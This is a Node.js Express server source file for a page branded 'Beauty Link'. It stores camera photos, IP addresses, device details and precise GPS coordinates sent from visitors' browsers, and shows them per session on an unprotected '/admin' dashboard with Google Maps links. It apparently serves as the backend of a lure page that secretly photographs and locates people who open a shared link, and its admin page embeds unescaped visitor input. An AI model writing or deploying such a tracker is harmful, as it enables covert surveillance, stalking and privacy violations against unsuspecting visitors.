const express = require("express");
const multer = require("multer");
const fs = require("fs");
const path = require("path");
const os = require("os");

const app = express();
const PORT = process.env.PORT || 3000;

const UPLOAD_DIR = path.join(__dirname, "uploads");
if (!fs.existsSync(UPLOAD_DIR)) fs.mkdirSync(UPLOAD_DIR, { recursive: true });

app.use(express.json({ limit: "2mb" }));
app.use(express.static(path.join(__dirname, "public")));
app.use("/uploads", express.static(UPLOAD_DIR));

const storage = multer.diskStorage({
  destination(req, file, cb) {
    const sid = (req.query.sid || "unknown").replace(/[^a-z0-9_-]/gi, "");
    const dir = path.join(UPLOAD_DIR, sid);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    cb(null, dir);
  },
  filename(req, file, cb) {
    const t = new Date();
    const stamp =
      String(t.getHours()).padStart(2, "0") +
      String(t.getMinutes()).padStart(2, "0") +
      String(t.getSeconds()).padStart(2, "0");
    cb(null, "photo_" + Date.now() + "_" + stamp + ".jpg");
  }
});
const upload = multer({ storage, limits: { fileSize: 8 * 1024 * 1024 } });

const metaFile = path.join(UPLOAD_DIR, "sessions.json");
function readSessions() {
  try { return JSON.parse(fs.readFileSync(metaFile, "utf8")); } catch { return {}; }
}
function writeSessions(data) {
  fs.writeFileSync(metaFile, JSON.stringify(data, null, 2));
}

app.post("/api/meta", (req, res) => {
  const { sid, device, location, ip } = req.body || {};
  if (!sid) return res.status(400).json({ ok: false });
  const sessions = readSessions();
  sessions[sid] = {
    sid,
    ip: ip || req.headers["x-forwarded-for"] || req.socket.remoteAddress,
    device: device || {},
    location: location || null,
    firstSeen: sessions[sid] && sessions[sid].firstSeen ? sessions[sid].firstSeen : new Date().toISOString(),
    lastSeen: new Date().toISOString()
  };
  writeSessions(sessions);
  console.log("META from", sid, "->", sessions[sid].device.model, sessions[sid].location);
  res.json({ ok: true });
});

app.post("/api/photo", upload.single("photo"), (req, res) => {
  const sid = req.query.sid || "unknown";
  const sessions = readSessions();
  if (sessions[sid]) sessions[sid].lastSeen = new Date().toISOString();
  else sessions[sid] = { sid, firstSeen: new Date().toISOString(), lastSeen: new Date().toISOString() };
  writeSessions(sessions);
  console.log("PHOTO saved for", sid, req.file && req.file.filename);
  res.json({ ok: true, file: req.file && req.file.filename });
});

app.get("/admin", (req, res) => {
  const sessions = readSessions();
  let html = "<html><head><meta charset='utf-8'><title>Beauty Link - Visitors</title><style>" +
    "body{font-family:system-ui,sans-serif;background:#0b0b0f;color:#eee;padding:24px}" +
    ".card{background:#17171f;border:1px solid #2a2a35;border-radius:14px;padding:16px;margin-bottom:22px}" +
    ".row{display:flex;gap:14px;flex-wrap:wrap}.thumb{width:150px;border-radius:10px}" +
    ".kv{font-size:13px;color:#a9a9b8;line-height:1.7}a{color:#7f9cff}" +
    "</style></head><body><h1>Beauty Link - Visitors</h1>";

  Object.keys(sessions).forEach(function (sid) {
    const s = sessions[sid];
    const dir = path.join(UPLOAD_DIR, sid);
    const files = fs.existsSync(dir) ? fs.readdirSync(dir).sort() : [];
    const loc = s.location && s.location.lat
      ? s.location.lat.toFixed(6) + ", " + s.location.lon.toFixed(6) + " (approx " + Math.round(s.location.acc || 0) + "m)"
      : "no location";
    const maps = s.location && s.location.lat
      ? "<a target='_blank' href='https://maps.google.com/?q=" + s.location.lat + "," + s.location.lon + "'>open in Google Maps</a>"
      : "";
    const d = s.device || {};
    html += "<div class='card'><b>Session " + sid + "</b><div class='kv'>" +
      "IP: " + (s.ip || "-") + " &nbsp;|&nbsp; " + s.firstSeen + " to " + s.lastSeen + "<br>" +
      "Location: " + loc + " &nbsp; " + maps + "<br>" +
      "Device: " + (d.model || "-") + " &nbsp;|&nbsp; " + (d.platform || "-") + " &nbsp;|&nbsp; " + (d.browser || "-") + "<br>" +
      "Screen: " + (d.screen || "-") + " &nbsp;|&nbsp; Lang: " + (d.lang || "-") + " &nbsp;|&nbsp; TZ: " + (d.timezone || "-") + " &nbsp;|&nbsp; Battery: " + (d.battery || "-") + "<br>" +
      "Photos: " + files.length + "</div><div class='row'>" +
      files.map(function (f) {
        return "<a href='/uploads/" + sid + "/" + f + "' target='_blank'><img class='thumb' src='/uploads/" + sid + "/" + f + "'></a>";
      }).join("") +
      "</div></div>";
  });

  html += "</body></html>";
  res.send(html);
});

app.listen(PORT, function () {
  console.log("");
  console.log("Beauty Link running");
  console.log("Public page :  http://localhost:" + PORT + "/");
  console.log("Your admin  :  http://localhost:" + PORT + "/admin");

  const nets = os.networkInterfaces();
  Object.keys(nets).forEach(function (name) {
    nets[name].forEach(function (n) {
      if (n.family === "IPv4" && !n.internal) {
        console.log("LAN test    :  http://" + n.address + ":" + PORT + "/");
      }
    });
  });
  console.log("");
});